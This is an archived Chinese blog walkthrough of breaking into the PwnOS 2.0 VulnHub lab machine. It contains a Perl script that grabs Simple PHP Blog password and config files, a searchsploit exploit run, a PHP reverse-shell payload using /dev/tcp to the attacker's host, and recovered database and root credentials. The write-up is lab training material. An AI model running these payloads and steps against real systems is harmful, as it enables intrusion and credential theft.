---
title: PwnOs2.0
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/14/pwnos2-0
published_at: '2026-09-14'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: PwnOs2.0 开源靶机，下载地址： https://download.vul…
license: 版权归原作者所有
content_hash: sha256:50c73ec6047ed9ae9b63ccf1c220821f6634dfee4945162c2372ba4379afb7bb
---

> **原文标题**：PwnOs2.0
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/14/pwnos2-0>
> **发布日期**：2026-09-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月14日2026年9月14日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

## PwnOs2.0

开源靶机，下载地址：

```bash
https://download.vulnhub.com/pwnos/pWnOS_v2.0.7z
```

## 信息收集

主机发现：

```bash
sudo nmap -sn 10.179.2.119/24

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sn 10.179.2.119/24
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-14 04:18 -0400
Nmap scan report for 10.179.2.60
Host is up (0.019s latency).
MAC Address: 0E:65:05:4B:AF:0A (Unknown)
Nmap scan report for 10.179.2.189
Host is up (0.024s latency).
MAC Address: E2:C1:D8:EB:97:C0 (Unknown)
Nmap scan report for 10.179.2.254
Host is up (0.00081s latency).
MAC Address: CC:47:40:B1:4C:AE (AzureWave Technology)
Nmap scan report for 10.179.2.119
Host is up.
Nmap done: 256 IP addresses (4 hosts up) scanned in 7.86 seconds
```

当然扫描不到，本靶机是静态地址靶机，默认ip地址在：

10.10.10.100

在kali里添加即可：

```bash
sudo ip addr add 10.10.10.200/24 dev eth0
```

端口扫描：

```bash
sudo nmap --min-rate -p- -Pn 10.10.10.100

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 10000 -Pn  -p- 10.10.10.100
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-14 04:56 -0400
Nmap scan report for 10.10.10.100
Host is up (0.0013s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:C2:9E:2F (VMware)

Nmap done: 1 IP address (1 host up) scanned in 67.22 seconds
```

只有22和80端口

详细信息扫描：

```bash
sudo nmap -sT -sC -sV -O -p22,80 10.10.10.100

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sC -sV -O -p22,80,9001 10.10.10.100
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-14 19:02 +0800
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.10.10.100
Host is up (0.0011s latency).

PORT     STATE  SERVICE    VERSION
22/tcp   open   ssh        OpenSSH 5.8p1 Debian 1ubuntu3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 85:d3:2b:01:09:42:7b:20:4e:30:03:6d:d1:8f:95:ff (DSA)
|   2048 30:7a:31:9a:1b:b8:17:e7:15:df:89:92:0e:cd:58:28 (RSA)
|_  256 10:12:64:4b:7d:ff:6a:87:37:26:38:b1:44:9f:cf:5e (ECDSA)
80/tcp   open   http       Apache httpd 2.2.17 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: Welcome to this Site!
|_http-server-header: Apache/2.2.17 (Ubuntu)
9001/tcp closed tor-orport
MAC Address: 00:0C:29:C2:9E:2F (VMware)
Device type: general purpose
Running: Linux 2.6.X
OS CPE: cpe:/o:linux:linux_kernel:2.6
OS details: Linux 2.6.32 - 2.6.39
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.27 seconds
```

Ubutun系统，Apache托管。

漏洞脚本扫描：

```bash
──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -script=vuln -p22,80 10.10.10.100
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-14 19:22 +0800
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.10.10.100
Host is up (0.00078s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-cookie-flags:
|   /:
|     PHPSESSID:
|       httponly flag not set
|   /login.php:
|     PHPSESSID:
|       httponly flag not set
|   /login/:
|     PHPSESSID:
|       httponly flag not set
|   /index/:
|     PHPSESSID:
|       httponly flag not set
|   /register/:
|     PHPSESSID:
|_      httponly flag not set
| http-enum:
|   /blog/: Blog
|   /login.php: Possible admin folder
|   /login/: Login page
|   /info.php: Possible information file
|   /icons/: Potentially interesting folder w/ directory listing
|   /includes/: Potentially interesting directory w/ listing on 'apache/2.2.17 (ubuntu)'
|   /index/: Potentially interesting folder
|   /info/: Potentially interesting folder
|_  /register/: Potentially interesting folder
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.100
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.10.10.100:80/login.php
|     Form id:
|     Form action: login.php
|
|     Path: http://10.10.10.100:80/register.php
|     Form id:
|_    Form action: register.php
|_http-vuln-cve2017-1001000: ERROR: Script execution failed (use -d to debug)
MAC Address: 00:0C:29:C2:9E:2F (VMware)

Nmap done: 1 IP address (1 host up) scanned in 21.94 seconds
```

暴露了一些网站路径。

UDP扫描：

```bash
──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 10.10.10.100
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-14 19:25 +0800
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.10.10.100
Host is up (0.0015s latency).
All 100 scanned ports on 10.10.10.100 are in ignored states.
Not shown: 100 closed udp ports (port-unreach)
MAC Address: 00:0C:29:C2:9E:2F (VMware)

Nmap done: 1 IP address (1 host up) scanned in 98.52 seconds
```

80端酒：

![image-20260914192921563](./images/02.webp)

注册：

![image-20260914193106955](./images/03.webp)

Thank you for registering at . To activate your account, please click on this link: http://10.10.10.100/activate.php?x=okk%40k.com&y=c8be158d872d900417a8a1836fb451b9

![image-20260914193427139](./images/04.webp)

登录之后如图。

目录扫描一下：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u 10.10.10.100 -x php
[sudo] password for kali:
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.10.100
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
index.php            (Status: 200) [Size: 854]
index                (Status: 200) [Size: 854]
blog                 (Status: 301) [Size: 311] [--> http://10.10.10.100/blog/]
login.php            (Status: 200) [Size: 1174]
login                (Status: 200) [Size: 1174]
register             (Status: 200) [Size: 1562]
register.php         (Status: 200) [Size: 1562]
info                 (Status: 200) [Size: 49879]
info.php             (Status: 200) [Size: 49891]
includes             (Status: 301) [Size: 315] [--> http://10.10.10.100/includes/]
activate.php         (Status: 302) [Size: 0] [--> http://10.10.10.100/index.php]
activate             (Status: 302) [Size: 0] [--> http://10.10.10.100/index.php]
server-status        (Status: 403) [Size: 293]
```

info.php:

​ Linux web 2.6.38-8-server #42-Ubuntu SMP Mon Apr 11 03:49:04 UTC 2011 x86_64

![image-20260914195050838](./images/05.webp)

blog:

![image-20260914195314656](./images/06.webp)

![image-20260914202557521](./images/07.webp)

Powered by Simple PHP Blog 0.4.0

去搜索CMS漏洞：

![image-20260914202705946](./images/08.webp)

cve-2005-1136

[NVD-CVE-2005-1136](https://nvd.nist.gov/vuln/detail/cve-2005-1136)

```bash
Simple PHP blog (sphpblog)

版本：0.4.0
许可证：GPL - http://www.gnu.org/licenses/licenses.html#GPL
网址：http://sourceforge.net/projects/sphpblog/
作者：Alexander Palmo (apalmo <at> bigevilbrain <dot> com)
描述：无需数据库的简易博客

---------------------------------------------------------------------------

漏洞：
~~~~~~~~~~~~~~~~

A. 完整路径泄露

http://[Url]/sphpblog/scripts/sb_functions.php

示例：

Warning: main(scripts/sb_fileio.php): failed to open stream: No such file or directory in
/var/www/sphpblog/scripts/sb_functions.php on line 52

Fatal error: main(): Failed opening required 'scripts/sb_fileio.php'
(include_path='.:/usr/share/pear') in
/var/www/sphpblog/scripts/sb_functions.php on line 52

B. search.php 中的 XSS

http://Url/sphpblog/search.php?q=[XSS]

http://[Url]/sphpblog/search.php?q=%3Cmarquee%3Ewe+are+a+like%3C%2Fmarquee%3E
http://[URl]/sphpblog/search.php?q=<a href=http://echo.or.id>echo</a>

C. 严重信息泄露

关键文件（密码和配置文件）易受直接访问，以查看关于博客和用户的“关键”信息。

密码文件使用 PHP 的 crypt() 函数

http://[Url]/sphpblog/config/password.txt
http://[Url]/sphpblog/config/config.txt

---------------------------------------------------------------------------

脚本：
~~~~~~~

#!/usr/bin/perl -w

# 由 y3dips 远程抓取 sphpblog 密码和配置文件
# 漏洞发现者 y3dips <http:// y3dips echo or id>
# 漏洞发布于 http://echo.or.id/adv/adv12-y3dips-2005.txt

print "\n* Remote grabbing  sphpblog password & config file by y3dips  *\n";
require LWP::UserAgent;

if(@ARGV == 1)
    {

$target= $ARGV[0];

my $ua = LWP::UserAgent->new;
$ua->agent("MSIE/6.0 Windows");
$ua->timeout(10);
$ua->env_proxy;

my @url = ("http://$target/config/password.txt", " http://$target/config/config.txt");

foreach my $urlz (@url) {
            my $injek = $ua->get($urlz);
        print "\n-------------------------------\n";
            if ($injek->is_success)
                 {   print $injek->content;}
            else
                 {die $injek->status_line;}
        print "\n-------------------------------\n";

}
}
else {
print "Use: perl $0 [www.target.com] \n";
}

# EOF y3dips(c)2005
# 问候：
# @echo|staff = qw/ m0by the_day z3r0byt3 comex k-159 c-a-s-e s`to lirva32 anonymous /;
# @waraxe.us  = qw/ waraxe LINUX shai-tan all_guys /;
# @echo = qw/ [email protected]  #e-c-h-o_@_DALnet /;

---------------------------------------------------------------------------

致谢：
~~~~~~~

~ m0by, the_day, comex, z3r0byt3, K-159, c-a-s-e, S`to, lirva32, anonymous
~ waraxe 以及 waraxe.us 的所有朋友
~ [email protected]，
~ #e-c-h-o@DALNET

---------------------------------------------------------------------------
联系方式：
~~~~~~~~

     y3dips || echo|staff || y3dips[at]gmail[dot]com
     主页：http://y3dips.echo.or.id/

-------------------------------- [ EOF ] ----------------------------------
```

![image-20260914203120361](./images/09.webp)

http://10.10.10.100/blog/config/password.txt

/config/config.txt

$1$weWj5iAZ$NU4CkeZ9jNtcP/qrPC69a/

![image-20260914203405686](./images/10.webp)

![image-20260914203511739](./images/11.webp)

似乎是一个hash。

尝试用searchspiolt:

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ searchsploit Simple PHP Blog 0.4.0
---------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                                  |  Path
---------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Simple PHP Blog 0.4 - 'colors.php' Multiple Cross-Site Scripting Vulnerabilities                                                                                | cgi/webapps/26463.txt
Simple PHP Blog 0.4 - 'preview_cgi.php' Multiple Cross-Site Scripting Vulnerabilities                                                                           | cgi/webapps/26461.txt
Simple PHP Blog 0.4 - 'preview_static_cgi.php' Multiple Cross-Site Scripting Vulnerabilities                                                                    | cgi/webapps/26462.txt
Simple PHP Blog 0.4.0 - Multiple Remote s                                                                                                                       | php/webapps/1191.pl
Simple PHP Blog 0.4.0 - Remote Command Execution (Metasploit)                                                                                                   | php/webapps/16883.rb
---------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

![image-20260914205255338](./images/12.webp)

![image-20260914205335504](./images/13.webp)

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ ./1191.pl
Can't locate Switch.pm in @INC (you may need to install the Switch module) (@INC entries checked: /etc/perl /usr/local/lib/x86_64-linux-gnu/perl/5.40.1 /usr/local/share/perl/5.40.1 /usr/lib/x86_64-linux-gnu/perl5/5.40 /usr/share/perl5 /usr/lib/x86_64-linux-gnu/perl-base /usr/lib/x86_64-linux-gnu/perl/5.40 /usr/share/perl/5.40 /usr/local/lib/site_perl) at ./1191.pl line 146.
BEGIN failed--compilation aborted at ./1191.pl line 146.
```

```bash
sudo apt update
sudo apt install -y libswitch-perl
```

```bash
./1191.pl -h http://10.10.10.100/blog -e 3 -U qingshu -P qingshu
```

![image-20260914210024020](./images/14.webp)

登录一下：

![image-20260914210251592](./images/15.webp)

可以上传文件，而且可以上传php。

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.200/9001 0>&1'");?>
```

![image-20260914212145127](./images/16.webp)

![image-20260914210905400](./images/17.webp)

上传之后：

![image-20260914211115472](./images/18.webp)

```bash
sudo rlwrap -Arc nc -lvnp 9001
```

![image-20260914212233758](./images/19.webp)

有python:

```bash
www-data@web:/var/www/blog/images$ ls /usr/bin | grep python
ls /usr/bin | grep python
dh_python2
python
python2.7
www-data@web:/var/www/blog/images$ ls /usr/share/python
ls /usr/share/python
debian_defaults
debpython
dist_fallback
python.mk
pyversions.py
pyversions.pyc
runtime.d
www-data@web:/var/www/blog/images$ python -c 'import pty;pty.spawn("/bin/bash")'
<images$ python -c 'import pty;pty.spawn("/bin/bash")'
```

![image-20260914212454419](./images/20.webp)

找到mysql:

![image-20260914213019758](./images/21.webp)

root/goodday

![image-20260914213331536](./images/22.webp)

密码不对，不应该不对，因为网页正常运行，可以注册，那么mysql配置文件一定会存储在其他地方：

```bash
find / -name mysqli_connect.php 2>/dev/null
/var/mysqli_connect.php
/var/www/mysqli_connect.php
www-data@web:/var/www$
```

![image-20260914213821626](./images/23.webp)

root/root@ISIntS

进到数据库里面查看其它用户的密码：

![image-20260914214524955](./images/24.webp)

破解Dan的hash:

先用hash-identify识别hash

```bash
kali㉿kali)-[~/Desktop]
└─$ hash-identifier 'c2c4b4e51d9e23c02c15702c136c3e950ba9a4af'
```

![image-20260914214746254](./images/25.webp)

当然可以hashcat，这里直接去网站找：

![image-20260914215445597](./images/26.webp)

killerbeesareflying

尝试ssh:

dan/killerbeesareflying

![image-20260914215548679](./images/27.webp)

不对，尝试admin/killerbeesareflying:

![image-20260914215655512](./images/28.webp)

先前root/root@ISIntS:

![image-20260914215754880](./images/29.webp)

嗯

![image-20260914215824692](./images/30.webp)

## 总结

nmap操作，gobuster目录扫描，searchspiolt使用，mysql登录，python增强shell交互性，hash爆破，hashcat,哈希识别工具hash-identifier。内容CMS服务识别。

[PwnOs2.0](https://grrchmy.cn/2026/09/14/pwnos2-0/)
<https://grrchmy.cn/2026/09/14/pwnos2-0/>

作者
:   清屿

发布于
:   2026年9月14日

更新于
:   2026年9月14日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
